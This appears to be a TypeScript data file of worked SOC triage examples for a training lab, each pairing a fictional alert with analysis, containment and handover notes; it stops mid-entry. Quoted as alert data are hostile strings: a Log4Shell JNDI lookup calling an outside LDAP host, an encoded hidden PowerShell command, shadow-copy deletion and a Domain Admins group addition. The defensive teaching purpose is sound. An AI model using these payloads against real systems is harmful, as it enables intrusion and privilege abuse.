// v119 — Worked examples: the study half of the Practice trainer.
//
// WHY: the user asked for REAL EXAMPLES to learn the step-by-step
// from — the kinds of alerts the Triage queue actually generates,
// walked INSIDE the Training Lab (no redirect). Each of the 23
// investigation types gets ONE canonical worked example: a realistic
// alert (entities, source, severity, description — engine-shaped)
// plus what a senior actually found and did at every step: the intel
// verdict, the scope result, the timeline, both stories, the
// disposition with containment, and the handover note. The Practice
// walker renders these as per-step "worked example" teaching panels,
// next to the interactive task.
//
// Pure data — deterministic, unit-testable.

import type { TrackLevel } from './practice-tracks'
import { trackStepsFor } from './practice-tracks'

export type Disposition = 'True Positive' | 'False Positive' | 'Benign True Positive'

export interface WorkedExample {
  typeId: string
  alert: {
    id: string
    title: string
    description: string
    source: string
    severity: 'Low' | 'Medium' | 'High' | 'Critical'
    category: string
    username?: string
    hostname?: string
    srcIP?: string
    dstIP?: string
    entities?: Array<{ value: string; type?: string }>
    createdAt: string
  }
  /** enrichment finding — what the intel/role lookups returned */
  intel: string
  /** correlation finding — the scope call */
  scope: string
  /** ordered events (L2/L3 tracks) */
  timeline: string
  /** the attack story, written the way the report will read */
  malicious: string
  /** the benign twin — the story that would close the alert */
  benign: string
  /** the single artifact that separates the two stories */
  separator: string
  /** retro-hunt finding across the estate (L3) */
  hunt?: string
  disposition: Disposition
  containment: string
  /** eradication + verification (L3) */
  eradication?: string
  /** the handover note itself */
  handover: string
}

// ---------------------------------------------------------------
// The 23 worked examples — one per investigation type.
// ---------------------------------------------------------------
export const WORKED_EXAMPLES: WorkedExample[] = [
  // ---- L1 ---------------------------------------------------
  {
    typeId: 'phishing',
    alert: {
      id: 'EXAMPLE-PHISH-01', title: 'Credential-harvest link clicked by finance user',
      description: 'User clicked amaz0n-secure[.]org login link from a mismatched sender; POST to the lookalike carried form data.',
      source: 'Proofpoint · Email Gateway', severity: 'High', category: 'phishing',
      username: 'j.tanaka', hostname: 'fin-ws-14', srcIP: '10.0.2.14',
      entities: [{ value: 'amaz0n-secure.org', type: 'domain' }, { value: 'm.ware@suppliers-hub.info', type: 'account' }, { value: '185.156.73.54', type: 'ip' }],
      createdAt: '2026-11-18T09:14:00Z',
    },
    intel: 'amaz0n-secure.org is 4 days old, parked behind 185.156.73.54 — a bulletproof host flagged by two intel feeds for credential harvesting. Sender domain suppliers-hub.info has no SPF/DKIM alignment with the envelope from.',
    scope: 'Pivoting the domain: 3 other users in AP finance got the same campaign mail at 09:02; only j.tanaka clicked (URL-click telemetry). No other alerts carry the host pair.',
    timeline: '09:02 campaign delivered to 4 mailboxes → 09:14 j.tanaka clicks on fin-ws-14 → 09:14 POST with form data to 185.156.73.54 → 09:15 second POST, session token requested.',
    malicious: 'A phishing operator harvested j.tanaka’s portal credentials via a lookalike domain and is replaying the session from the bulletproof host.',
    benign: 'Marketing sent a supplier-portal reminder through a new SaaS mail tool; the lookalike domain is their tracking link and the POST is the form submit.',
    separator: 'The URL-click telemetry plus the two POSTs — marketing tracking never carries credential-shaped form data to a 4-day-old domain.',
    disposition: 'True Positive',
    containment: 'Force password reset + revoke sessions for j.tanaka; block amaz0n-secure.org and 185.156.73.54 at gateway and DNS; purge the campaign from the other 3 mailboxes.',
    handover: 'TP — credential harvest. j.tanaka clicked 09:14, 2 POSTs to 185.156.73.54 (amaz0n-secure.org, 4d old, 2 feeds). Reset + revoke done, block pushed, 3 peer mailboxes purged. Residual: none of the 3 peers clicked; no wire evidence of the host IP.',
  },
  {
    typeId: 'malware',
    alert: {
      id: 'EXAMPLE-MALWARE-01', title: 'Dropper chain: winword.exe → powershell.exe from temp',
      description: 'Word process spawned PowerShell executing a base64 blob written to %TEMP%\\inv.exe, then run.',
      source: 'CrowdStrike · EDR', severity: 'High', category: 'malware',
      username: 'r.okafor', hostname: 'hr-ws-07', srcIP: '10.0.4.7',
      entities: [{ value: 'hr-ws-07', type: 'host' }, { value: 'inv.exe', type: 'file' }, { value: '9f2c…b41d', type: 'hash' }],
      createdAt: '2026-11-18T10:41:00Z',
    },
    intel: 'Hash 9f2c…b41d: one engine flags it as a generic dropper, three clean — low-confidence signature, but the parent-child chain (winword → powershell → temp-write → execute) is behavioral and standalone.',
    scope: 'Same hash on one other endpoint (hr-ws-02, 11:03, same user opened the same attachment from the same mail). No other hosts carry the pair.',
    timeline: '10:39 attachment opened → 10:41 powershell drops inv.exe to %TEMP% → 10:41 inv.exe executes, beacons 45.9.148.83:443 → 11:03 second host repeats the chain.',
    malicious: 'A malicious document dropper executed on two HR endpoints, establishing outbound C2 to a fresh host.',
    benign: 'An HR macro template from a vendor uses PowerShell to install an invoice add-in from temp.',
    separator: 'The C2 beacon shape and the vendor check — no signed vendor binary, and the “add-in” beacons to a 3-day-old host.',
    disposition: 'True Positive',
    containment: 'Isolate hr-ws-07 and hr-ws-02 (reversible), block 45.9.148.83 at the perimeter, hunt the mail for other recipients.',
    handover: 'TP — dropper on hr-ws-07 + hr-ws-02 (hash 9f2c…b41d). Chain: doc → powershell → %TEMP% inv.exe → beacon 45.9.148.83:443 at 10:41/11:03. Both hosts isolated, IP blocked. Residual: mailbox sweep for the source attachment pending.',
  },
  {
    typeId: 'auth-anomalies',
    alert: {
      id: 'EXAMPLE-AUTH-01', title: 'Impossible travel: Frankfurt sign-in 40 min after Osaka',
      description: 'Successful MFA sign-in from 185.220.101.7 (DE) 40 minutes after a sign-in from Osaka on the same account.',
      source: 'Identity Vault · Identity', severity: 'Medium', category: 'auth-anomalies',
      username: 'k.suzuki',
      entities: [{ value: 'k.suzuki', type: 'account' }, { value: '185.220.101.7', type: 'ip' }],
      createdAt: '2026-11-18T07:55:00Z',
    },
    intel: '185.220.101.7 sits in a known VPN egress range (AS 9009, M247). k.suzuki is a standard sales user — not a service account, no travel on file this week.',
    scope: 'Same account shows one more MFA-approved sign-in from the VPN range last night, and two “MFA push denied” before the approval — the push-bombing pattern.',
    timeline: '02:41 Osaka sign-in (user’s normal pattern) → 07:12 two MFA pushes denied → 07:14 push approved → 07:15 Frankfurt sign-in from VPN range → 07:55 impossible-travel correlation fires.',
    malicious: 'Session-hijack or push-bombing: the attacker fatigued the user into approving an MFA prompt and signed in through a German VPN egress.',
    benign: 'The user is traveling and connected through a corporate VPN that egresses in Frankfurt.',
    separator: 'The two DENIED pushes before the approval — a traveling user denies nothing; a fatigued user denies twice then approves by accident.',
    disposition: 'True Positive',
    containment: 'Revoke all sessions for k.suzuki, force re-registration of MFA, require password reset before next sign-in.',
    handover: 'TP — MFA fatigue on k.suzuki. 2 denied pushes then approval 07:14; sign-ins from M247 VPN egress 185.220.101.7. Sessions revoked, MFA re-registration forced. Residual: confirm with the user by phone; check what the session accessed (mail rules, files).',
  },
  {
    typeId: 'bruteforce',
    alert: {
      id: 'EXAMPLE-BRUTE-01', title: 'Password spray: 212 failures across 34 accounts, one success',
      description: 'Distributed failures from 91.240.118.222 against 34 accounts using two passwords; success on svc-backup.',
      source: 'Splunk · SIEM', severity: 'High', category: 'bruteforce',
      username: 'svc-backup',
      entities: [{ value: '91.240.118.222', type: 'ip' }, { value: 'svc-backup', type: 'account' }],
      createdAt: '2026-11-18T03:20:00Z',
    },
    intel: '91.240.118.222 is a known brute-forcer in three feeds. The one success — svc-backup — is a service account with a stale password and log-on-as-batch rights.',
    scope: 'Spray ran 02:50–03:12 against 34 accounts; success at 03:04. After the success: no follow-on activity from the IP in the next 6 hours — unusual for a spray operator.',
    timeline: '02:50 spray begins (2 passwords × 34 accounts, slow cadence) → 03:04 svc-backup authenticates → 03:12 spray stops → 03:20 SIEM rule fires. No post-auth actions logged.',
    malicious: 'An attacker password-sprayed the perimeter and obtained svc-backup, holding access for later use.',
    benign: 'A misconfigured backup scheduler is retrying with an old password — but the spray pattern (many accounts, two passwords) rules that out.',
    separator: 'The account mix: a scheduler retries ONE account many times; this tried 34 accounts twice each, then stopped on success.',
    disposition: 'True Positive',
    containment: 'Disable svc-backup, rotate its credential, block 91.240.118.222, audit what the account could reach.',
    handover: 'TP — spray from 91.240.118.222 (3 feeds), success on svc-backup at 03:04, no follow-on yet. Disabled + rotated + IP blocked. Residual: check whether “no follow-on” means they saved the credential — monitor for auth from other source IPs.',
  },
  {
    typeId: 'dns-network',
    alert: {
      id: 'EXAMPLE-DNS-01', title: 'DNS TXT response size anomaly — possible beacon channel',
      description: 'Host fin-ws-14 issued 47 TXT queries to ns1.update-cdn.info in 20 minutes; responses 180–220 bytes.',
      source: 'Zeek · NDR', severity: 'Medium', category: 'dns-network',
      username: 'j.tanaka', hostname: 'fin-ws-14',
      entities: [{ value: 'ns1.update-cdn.info', type: 'domain' }, { value: 'fin-ws-14', type: 'host' }],
      createdAt: '2026-11-18T14:10:00Z',
    },
    intel: 'update-cdn.info: 11 days old, no MX, registrar is a known bulletproof provider. No CDN company ships updates by DNS TXT.',
    scope: 'Only fin-ws-14 queries it; the cadence is near-perfect 25s intervals — machine-driven, not user browsing.',
    timeline: '13:50 first TXT query (after a browser process restart) → 25s cadence for 47 queries → 14:10 NDR rule fires.',
    malicious: 'Malware on fin-ws-14 uses DNS TXT as a C2 channel: the queries are the beacon, the response payloads the commands.',
    benign: 'A poorly-written software updater polls its update server via TXT records.',
    separator: 'The registrar age + payload size banding + fixed cadence — real update servers answer over HTTPS with varied sizes, and are not 11 days old.',
    disposition: 'True Positive',
    containment: 'Isolate fin-ws-14, sinkhole update-cdn.info at the resolver, capture the TXT payloads for decoding before the next query window.',
    handover: 'TP — DNS TXT C2 on fin-ws-14 → ns1.update-cdn.info (11d old, bulletproof registrar), 25s beacon, 47 queries. Host isolated, domain sinkholed. Residual: TXT payloads not yet decoded — capture on next window before they rotate.',
  },
  {
    typeId: 'recon',
    alert: {
      id: 'EXAMPLE-RECON-01', title: 'External port sweep: 1,300 SYN probes in 4 minutes',
      description: 'One source scanned 1,300 high ports across the DMZ range; 6 answered SYN-ACK.',
      source: 'Zeek · NDR', severity: 'Low', category: 'recon',
      username: '—',
      entities: [{ value: '193.142.146.50', type: 'ip' }, { value: 'dmz-range', type: 'network' }],
      createdAt: '2026-11-18T02:30:00Z',
    },
    intel: '193.142.146.50: a scanning service on paper, but it maps to no paid scan window in the vuln-management calendar — unattributed.',
    scope: 'Six DMZ services answered: 443, 8443 (expected), plus 5900 and 3389 on two hosts that should not expose management ports at all.',
    timeline: '02:26 sweep begins → 02:28 RDP 3389 answers on dmz-app-03 → 02:29 VNC 5900 answers on dmz-file-02 → 02:30 sweep ends, NDR rule fires. No connection attempts into the open ports yet.',
    malicious: 'Pre-attack reconnaissance mapping the DMZ, finding exposed management ports for a later intrusion.',
    benign: 'The scheduled vuln scanner doing its sweep — but the calendar says the next window is Friday.',
    separator: 'The scan-window calendar: no authorized scan was due, and two open management ports have no change-ticket.',
    disposition: 'Benign True Positive',
    containment: 'Close ports 5900/3389 on the two DMZ hosts (change ticket), monitor the source IP, add the sweep signature to watch-list for repeat.',
    handover: 'B-TP — recon-pattern sweep from 193.142.146.50 (no authorized window). Found RDP open on dmz-app-03 and VNC on dmz-file-02 — tickets filed to close both. Watch for connection attempts, not more probes. Residual: source unattributed; if it returns, escalate.',
  },
  // ---- L2 ---------------------------------------------------
  {
    typeId: 'scripting',
    alert: {
      id: 'EXAMPLE-SCRIPT-01', title: 'Encoded PowerShell: -enc base64 from scheduled task',
      description: 'rundll32 spawned powershell -nop -w hidden -enc SQBFAF… executing from a scheduled task named OneDriveSync.',
      source: 'CrowdStrike · EDR', severity: 'High', category: 'scripting',
      username: 'svc-tanaka', hostname: 'eng-ws-22',
      entities: [{ value: 'eng-ws-22', type: 'host' }, { value: 'OneDriveSync', type: 'task' }],
      createdAt: '2026-11-18T06:00:00Z',
    },
    intel: 'The decoded blob reads a .NET assembly from a user-writable path and injects into a signed binary. The task “OneDriveSync” runs hourly — real OneDrive does not schedule PowerShell.',
    scope: 'Task exists on 5 engineering hosts; 3 show the same injection event. Creator: the same GPO-deployed script pushed last month — check the GPO.',
    timeline: '05:00 task fires (hourly) → powershell -enc decodes → assembly loaded from C:\\Users\\Public\\netfx.dll → injected into explorer.exe → 06:00 alert correlates the chain across hosts.',
    malicious: 'An implanted scheduled task loads a staged .NET implant on a fixed cadence across engineering endpoints.',
    benign: 'An admin pushed an inventory script through GPO with sloppy encoding (IT does encode scripts — the classic lookalike).',
    separator: 'The GPO audit log: the GPO that deployed “OneDriveSync” is NOT in the change record, and its author is a contractor whose account was disabled last week.',
    disposition: 'True Positive',
    containment: 'Isolate the 3 hosts with injection evidence, disable the GPO link, kill the task fleet-wide, capture netfx.dll before removal.',
    handover: 'TP — LOLBin persistence: fake “OneDriveSync” task, encoded loader, injected into explorer on 3/5 hosts. GPO author = disabled contractor account — treat as compromised management. GPO unlinked, hosts isolated, sample captured. Residual: audit what the contractor GPO touched; rotate the credentials it could read.',
  },
  {
    typeId: 'ransomware',
    alert: {
      id: 'EXAMPLE-RANSOM-01', title: 'Canary files modified en masse + vssadmin shadow delete',
      description: 'Canary-file rule fired: 900 modifications in 60s on fs-02; vssadmin delete shadows observed in parent process.',
      source: 'CrowdStrike · EDR', severity: 'Critical', category: 'ransomware',
      hostname: 'fs-02', username: 'svc-share',
      entities: [{ value: 'fs-02', type: 'host' }, { value: 'vssadmin.exe', type: 'process' }],
      createdAt: '2026-11-18T21:47:00Z',
    },
    intel: 'Encryption extension .wcry4 maps to a known strain with a published decryptor for old versions — this sample’s version is 2 days ahead of the published tool. No negotiable shortcut.',
    scope: 'fs-02 is patient-zero visible, but the same credential (svc-share) mounts 4 more file servers — assume all 5 are at risk; two already show extension changes.',
    timeline: '21:38 svc-share logon on fs-02 → 21:44 shadow copies deleted → 21:46 mass-write begins (900 files/min) → 21:47 canary rule fires → 21:48 peer servers show first extensions.',
    malicious: 'Ransomware running under the shared service account, deleting recovery points then encrypting mounted shares in order.',
    benign: 'A backup job rewriting files — no backup job deletes shadow copies or rewrites extensions at 900 files/min.',
    separator: 'The shadow-copy deletion — no legitimate job removes recovery points as a first act.',
    disposition: 'True Positive',
    containment: 'Network-isolate all 5 file servers NOW (ransomware minutes = encrypted shares); disable svc-share; pull the plug on encryption mid-write to preserve partial files. Forensics after isolation.',
    handover: 'TP — active ransomware (.wcry4, ahead of public decryptor). Patient zero fs-02 via svc-share logon 21:38, shadows deleted 21:44, encryption 21:46, spread to peers 21:48. All 5 servers isolated, svc-share disabled. Residual: entry vector unknown; do NOT restore until the logon source of svc-share is explained.',
  },
  {
    typeId: 'priv-esc',
    alert: {
      id: 'EXAMPLE-PRIVESC-01', title: 'Token manipulation: svc-account added to Domain Admins',
      description: 'net group "Domain Admins" svc-helpdesk /add executed on dc-01 under an engineer’s session.',
      source: 'Splunk · SIEM', severity: 'Critical', category: 'priv-esc',
      username: 'svc-helpdesk', hostname: 'dc-01',
      entities: [{ value: 'svc-helpdesk', type: 'account' }, { value: 'dc-01', type: 'host' }],
      createdAt: '2026-11-18T16:20:00Z',
    },
    intel: 'svc-helpdesk had delegated rights to reset passwords — enough to bootstrap, not enough to modify Domain Admins. The executing session belongs to an engineer on vacation.',
    scope: 'Same engineer session performed 2 LDAPenumerations and one password reset in the previous 10 minutes. The vacationing engineer did not log in — session token theft or a stolen credential.',
    timeline: '16:08 engineer account authenticates (impossible location) → 16:11 LDAP enumeration of privileged groups → 16:15 password reset on a peer admin → 16:20 DA group modification → 16:20 SIEM rule fires.',
    malicious: 'An attacker with the engineer’s credential escalated a helpdesk service account into Domain Admins to establish durable directory control.',
    benign: 'A change ticketed the engineer to fix group membership remotely.',
    separator: 'The ticket system and the vacation calendar — no change ticket exists, and the engineer is on a beach with no remote session.',
    disposition: 'True Positive',
    containment: 'Remove svc-helpdesk from Domain Admins, disable the engineer account, force tier-0 credential rotation, take dc-01 offline for forensics.',
    handover: 'TP — privilege escalation on dc-01. Engineer session (owner on vacation) added svc-helpdesk to Domain Admins at 16:20 after enumeration + a password reset. Group change reverted, engineer account disabled, tier-0 rotation started. Residual: assume full directory compromise until DC forensics clear; root entry into the engineer account still unknown.',
  },
  {
    typeId: 'persistence',
    alert: {
      id: 'EXAMPLE-PERSIST-01', title: 'New autorun key points to unsigned binary in Public folder',
      description: 'HKCU\\…\\Run\\OneDriveUpdate = C:\\Users\\Public\\odupd.exe; binary unsigned, created 4 minutes before the registry write.',
      source: 'CrowdStrike · EDR', severity: 'High', category: 'persistence',
      hostname: 'eng-ws-11', username: 'm.haas',
      entities: [{ value: 'eng-ws-11', type: 'host' }, { value: 'odupd.exe', type: 'file' }, { value: 'HKCU\\Run\\OneDriveUpdate', type: 'registry' }],
      createdAt: '2026-11-18T08:12:00Z',
    },
    intel: 'odupd.exe: unsigned, low VT coverage, PE compiled 4 minutes before install — “compiled on the box” tooling. Registry path masquerades as OneDrive update.',
    scope: 'Same filename found on eng-ws-11 and lab-ws-03, both used by m.haas this week; lab-ws-03 shows the same Run key created two days earlier — dwell time is ≥2 days.',
    timeline: 'Nov 16 07:58 file dropped on lab-ws-03 → Nov 16 08:02 Run key created there → Nov 18 08:04 odupd.exe re-dropped on eng-ws-11 → 08:08 Run key → 08:12 EDR rule fires. Implant re-staged with each login.',
    malicious: 'A user-scoped stager persists via a Run key masquerading as OneDrive, re-staging itself as the user moves between hosts.',
    benign: 'A user installed a sync tool that writes a Run entry and lives in Public.',
    separator: 'The compile timestamp 4 minutes before install — no vendor compiles its update binary on your endpoint.',
    disposition: 'True Positive',
    containment: 'Isolate eng-ws-11, remove the Run key + binary on both hosts, rotate m.haas credentials (the implant runs in their context).',
    handover: 'TP — Run-key persistence (OneDriveUpdate → odupd.exe, unsigned, compiled-on-box). Two hosts, dwell ≥2 days, follows m.haas logins. Keys/binaries removed, host isolated, credentials rotated. Residual: find the delivery vector — how odupd.exe first landed on lab-ws-03 (mail/browser log pending).',
  },
  {
    typeId: 'lateral',
    alert: {
      id: 'EXAMPLE-LATERAL-01', title: 'WMI execution surge from it-ws-05 to 12 servers',
      description: 'it-ws-05 issued 34 WmiPrvSE process-creation calls against 12 servers in 9 minutes, each launching cmd /c whoami.',
      source: 'Splunk · SIEM', severity: 'High', category: 'lateral',
      username: 'a.petrov', hostname: 'it-ws-05',
      entities: [{ value: 'it-ws-05', type: 'host' }, { value: 'a.petrov', type: 'account' }],
      createdAt: '2026-11-18T13:05:00Z',
    },
    intel: 'a.petrov is an IT admin — the account CAN do this. The destination set is mixed-domain (app + db + file), which no documented maintenance window covers.',
    scope: 'The same 12 servers received the same whoami probe from it-ws-05 on two previous days at different hours — a recurring sweep, not a one-off push.',
    timeline: '12:56 WMI burst begins → 12:57–13:04 whoami on 12 servers (2 failures) → 13:05 rule fires. Two prior sweeps: Nov 15 03:11, Nov 17 15:40 (out-of-hours).',
    malicious: 'An attacker holding a.petrov’s credential runs reconnaissance sweeps over WMI to map reachable servers and privileges.',
    benign: 'An admin script checking server reachability — but scripts run on schedule, not three times at random hours, and don’t fail twice.',
    separator: 'The out-of-hours repetition + the 2 failures — scheduled tooling does not fail on the same hosts three days running without a ticket.',
    disposition: 'True Positive',
    containment: 'Isolate it-ws-05, reset a.petrov, block WMI from the workstation subnet to servers (allow-list the jump host), check the 12 servers for follow-on.',
    handover: 'TP — WMI recon sweeps from it-ws-05 (a.petrov, IT admin) to 12 servers, recurring 3 days out-of-hours, 2 recurring failures. Credential likely stolen (phish?). Host isolated, account reset, WMI paths locked to jump host. Residual: hunt what ELSE a.petrov touched; the 2 failing servers may hold the next-stage payload.',
  },
  {
    typeId: 'c2',
    alert: {
      id: 'EXAMPLE-C2-01', title: 'Cobalt Strike beacon profile on 443 with jittered sleep',
      description: 'Periodic HTTPS POSTs to cdn-metrics.io/api/v1/check, 60s±15% jitter, UA locked to IE11 on a Chrome-only host.',
      source: 'Zeek · NDR', severity: 'Critical', category: 'c2',
      hostname: 'eng-ws-22',
      entities: [{ value: 'cdn-metrics.io', type: 'domain' }, { value: 'eng-ws-22', type: 'host' }],
      createdAt: '2026-11-18T11:30:00Z',
    },
    intel: 'cdn-metrics.io: 9 days old, behind a host that flipped to a new IP 2 days ago (domain fronting rotation). JA3 matches a public CS beacon profile; the malleable profile mimics a fake metrics API.',
    scope: 'Two more endpoints beacon the same domain (eng-ws-19, lab-ws-03) — consistent with the persistence example: this is a 3-host campaign, not one sighting.',
    timeline: 'Beacon check-ins every 60s±jitter since at least Nov 16 (first NDR sighting) → domain IP rotated Nov 17 → 11:30 rule correlates profile + UA mismatch. Dwell ≥2 days.',
    malicious: 'A Cobalt Strike implant maintains command channels over HTTPS on three engineering hosts, rotating fronting infrastructure.',
    benign: 'A monitoring agent phoning home to its metrics endpoint.',
    separator: 'The UA lock (IE11 on a Chrome-only fleet) + the ±15% jitter — real agents identify honestly and retry on backoff, they don’t jitter to dodge averaging.',
    disposition: 'True Positive',
    containment: 'Isolate the 3 hosts, block/sinkhole cdn-metrics.io, capture memory from one host before isolation lifts (config extraction).',
    handover: 'TP — CS beacon (malleable metrics-API profile) on eng-ws-22/-19/lab-ws-03, 60s jitter, fronting domain rotated Nov 17, dwell ≥2 days. All 3 isolated, domain blocked. Residual: extract beacon config from memory for the full C2 map; entry vector on lab-ws-03 links to the persistence case EXAMPLE-PERSIST-01.',
  },
  {
    typeId: 'exfil',
    alert: {
      id: 'EXAMPLE-EXFIL-01', title: '2.1 GB outbound to private S3 bucket over HTTPS',
      description: 'hr-ws-07 uploaded 2.1 GB in 340 PUTs to s3.eu-central-1.amazonaws.com/bucket-x7k; owner unattributed.',
      source: 'Zeek · NDR', severity: 'High', category: 'exfil',
      username: 'r.okafor', hostname: 'hr-ws-07',
      entities: [{ value: 'hr-ws-07', type: 'host' }, { value: 'bucket-x7k', type: 'bucket' }],
      createdAt: '2026-11-18T18:45:00Z',
    },
    intel: 'bucket-x7k is not in the org’s cloud asset inventory — externally owned, created 3 days ago. Access key used belongs to r.okafor’s personal IAM user, not the org role.',
    scope: 'Same bucket received data from hr-ws-07 on two prior evenings (11.6 GB total). r.okafor’s account also created the IAM key the same day the uploads began.',
    timeline: 'Nov 15 22:00 first upload window (1.4 GB) → Nov 17 22:10 second (8.1 GB) → Nov 18 18:30 third window begins → 18:45 NDR threshold rule fires. Uploads are out-of-hours, steady PUT cadence.',
    malicious: 'Data staged then pushed to an attacker-owned bucket using a personal IAM key created for the purpose.',
    benign: 'An HR employee backing up shared files to their personal AWS account.',
    separator: 'The bucket ownership + key creation date: a personal backup predates and explains its own key; a 3-day-old bucket with a same-week key that HR never ticketed does not.',
    disposition: 'True Positive',
    containment: 'Suspend r.okafor’s IAM key + account access, isolate hr-ws-07, request bucket takedown via cloud abuse contact, enumerate what the uploads contained.',
    handover: 'TP — staged exfil to s3 bucket-x7k (unowned, 3d old) from hr-ws-07, 11.6 GB over 3 nights, via personal IAM key created same week. Key revoked, host isolated, takedown filed. Residual: data classification of what left (HR roster files suspected — privacy notification path).',
  },
  {
    typeId: 'cloud',
    alert: {
      id: 'EXAMPLE-CLOUD-01', title: 'New IAM user with admin policy created by unused SSO role',
      description: 'Role sso-legacy (dormant 8 months) created IAM user "ops-deploy" and attached AdministratorAccess.',
      source: 'CloudTrail · AWS', severity: 'Critical', category: 'cloud',
      entities: [{ value: 'sso-legacy', type: 'role' }, { value: 'ops-deploy', type: 'account' }, { value: 'AdministratorAccess', type: 'policy' }],
      createdAt: '2026-11-18T05:12:00Z',
    },
    intel: 'sso-legacy is pre-SSO-migration leftover — its trust policy was never tightened. The session came from a Tor egress IP. ops-deploy generated access keys 3 minutes after creation.',
    scope: 'ops-deploy ran API calls against 4 accounts in the org (assume role chaining) and started an instance in a sandbox account — the blast radius is multi-account.',
    timeline: '04:58 sso-legacy assumed from Tor egress → 05:09 user ops-deploy created, admin policy attached → 05:12 API keys generated → 05:20 cross-account role chaining → instance launched 05:33.',
    malicious: 'An attacker exploited a dormant over-permissive role to mint a durable admin identity and pivot across the org’s accounts.',
    benign: 'A legacy automation pipeline woke up and re-provisioned its user.',
    separator: 'The Tor egress + 8-month dormancy — pipelines wake on schedules, not from Tor, and pipelines don’t mint new admins.',
    disposition: 'True Positive',
    containment: 'Disable + delete ops-deploy everywhere, revoke sso-legacy trust, kill the sandbox instance, rotate any secrets the chained roles could read.',
    handover: 'TP — dormant role sso-legacy (untightened trust) assumed from Tor; minted ops-deploy with AdministratorAccess, chained 4 accounts, launched an instance. Identity deleted, trust revoked, instance killed. Residual: audit what the chained roles touched in the other 3 accounts; cloud session logs show data Describe* calls — check for enumeration → staging.',
  },
  {
    typeId: 'admin',
    alert: {
      id: 'EXAMPLE-ADMIN-01', title: 'Firewall rule opened 0.0.0.0/0 → RDP on the jump host',
      description: 'Config change via API opened any-source RDP to jump-01; author token belongs to a terminated contractor.',
      source: 'Palo Alto · Firewall', severity: 'Critical', category: 'admin',
      hostname: 'jump-01',
      entities: [{ value: 'jump-01', type: 'host' }, { value: '0.0.0.0/0', type: 'cidr' }, { value: 'contractor-341', type: 'account' }],
      createdAt: '2026-11-18T09:40:00Z',
    },
    intel: 'contractor-341 was offboarded 6 weeks ago — the API token should have died with them. Token last rotated 5 weeks ago (post-termination): someone kept it alive.',
    scope: 'The same token made 3 earlier config reads this week (mapping the rule base) before the write. No login attempts through the new rule yet — pre-positioning.',
    timeline: 'Nov 15 23:00 rule base read #1 → Nov 17 02:00 reads #2/#3 → Nov 18 09:38 the open-RDP rule written → 09:40 change-correlation alert fires.',
    malicious: 'A retained contractor token is quietly reconfiguring the perimeter to open a management path for later use.',
    benign: 'An emergency change to fix remote access — but no ticket, out-of-hours, with a dead contractor’s token.',
    separator: 'The author identity + ticket system: no change ticket exists and the token’s owner left 6 weeks ago.',
    disposition: 'True Positive',
    containment: 'Revert the rule immediately, revoke the token, audit ALL changes by that token since termination, treat jump-01 as exposed and reimage.',
    handover: 'TP — perimeter tampering: open-RDP rule on jump-01 written via terminated contractor’s retained API token (recon reads Nov 15/17, write Nov 18 09:38). Rule reverted, token revoked, jump-01 reimage scheduled. Residual: full audit of the token’s 6-week change history; assume any rule it touched is suspect.',
  },
  {
    typeId: 'insider',
    alert: {
      id: 'EXAMPLE-INSIDER-01', title: 'Pre-departure bulk access to customer CRM records',
      description: 'Sales user opened 1,800 customer records in 40 minutes, including records outside their region — 5 days after resignation filed.',
      source: 'Salesforce · SaaS Audit', severity: 'High', category: 'insider',
      username: 'd.kim',
      entities: [{ value: 'd.kim', type: 'account' }, { value: 'crm-export', type: 'action' }],
      createdAt: '2026-11-18T15:00:00Z',
    },
    intel: 'HR context: resignation effective Nov 23. Access pattern: 45 records/minute sustained — scripted, not browsing. No export event logged, but the browser page-cache limit makes reads alone exfil-capable.',
    scope: 'Region-mix unusual: d.kim covers APAC, 40% of the reads are EMEA records. Same pattern twice before (Nov 16, Nov 17) at lower volume — ramping.',
    timeline: 'Nov 13 resignation filed → Nov 16 400-record session → Nov 17 700 records → Nov 18 1,800 records across regions → 15:00 audit rule fires. Volume doubles daily.',
    malicious: 'A departing employee is harvesting the customer base (contacts, deal sizes) to take to a competitor.',
    benign: 'Account cleanup / handover preparation ahead of departure.',
    separator: 'The region-mix + scripted cadence + ramping volume: handover prep reads ONE region at human speed, not all regions at 45/minute doubling daily.',
    disposition: 'Benign True Positive',
    containment: 'No adversary — a policy case: restrict d.kim to APAC read-only, alert on export, engage HR + legal with the audit trail (do not tip off before legal signs off).',
    handover: 'B-TP (insider) — d.kim (resigning Nov 23) scripting bulk reads across regions, ramping since Nov 16, no exports logged. Access restricted, export alerts armed, HR/legal engaged with the trail. Residual: determine destination of any data via endpoint DLP USB/browser checks; treat 11.6 GB question as separate.',
  },
  {
    typeId: 'vuln-exploit',
    alert: {
      id: 'EXAMPLE-VULN-01', title: 'Exploit attempt: Log4Shell JNDI string in HTTP header',
      description: 'User-Agent carries ${jndi:ldap://185.34.12.9/a} against 6 internet-facing Java services; one returned a 500 and an outbound LDAP probe.',
      source: 'WAF · Perimeter', severity: 'Critical', category: 'vuln-exploit',
      entities: [{ value: '185.34.12.9', type: 'ip' }, { value: 'app-java-03', type: 'host' }],
      createdAt: '2026-11-18T04:20:00Z',
    },
    intel: 'Six services targeted, five rejected cleanly. app-java-03 answered 500 AND originated an LDAP connection to 185.34.12.9 seconds later — the return-connection is exploitation, not attempt.',
    scope: 'The same source IP probed the WAF with 40 other JNDI variants over 2 hours — mass scanning, but only app-java-03 shows the outbound callback.',
    timeline: '02:00 variant scanning begins → 04:19 the ${jndi:ldap} UA hits app-java-03 → 04:19:40 outbound LDAP to 185.34.12.9 → 04:20 WAF + NDR correlation fires. Exploitation window is <60s old.',
    malicious: 'Log4Shell RCE: the app deserialized the JNDI string and called back to the attacker’s LDAP — code execution likely.',
    benign: 'A vulnerability scanner testing for Log4Shell.',
    separator: 'The outbound callback from the app itself — scanners cause the inbound string, only successful exploitation causes the app to call home.',
    disposition: 'True Positive',
    containment: 'Isolate app-java-03 (keep volatile memory), block 185.34.12.9, patch/wrap the service, hunt the app for webshells in the webroot and new scheduled jobs.',
    handover: 'TP — Log4Shell on app-java-03: JNDI UA 04:19, LDAP callback 04:19:40 to 185.34.12.9 (exploited, not just probed; 5 peer services clean). Host isolated with memory intact, IP blocked. Residual: webroot + persistence hunt in progress; assume credential theft from process memory until disproven — rotate the service account.',
  },
  {
    typeId: 'discovery',
    alert: {
      id: 'EXAMPLE-DISC-01', title: 'AD enumeration: bloodhound-style LDAP graph walk',
      description: '2,400 LDAP queries in 3 minutes from a workstation: all groups, all ACLs, session enumeration — SharpHound signature.',
      source: 'Splunk · SIEM', severity: 'High', category: 'discovery',
      username: 'm.haas', hostname: 'eng-ws-11',
      entities: [{ value: 'eng-ws-11', type: 'host' }, { value: 'm.haas', type: 'account' }],
      createdAt: '2026-11-18T07:15:00Z',
    },
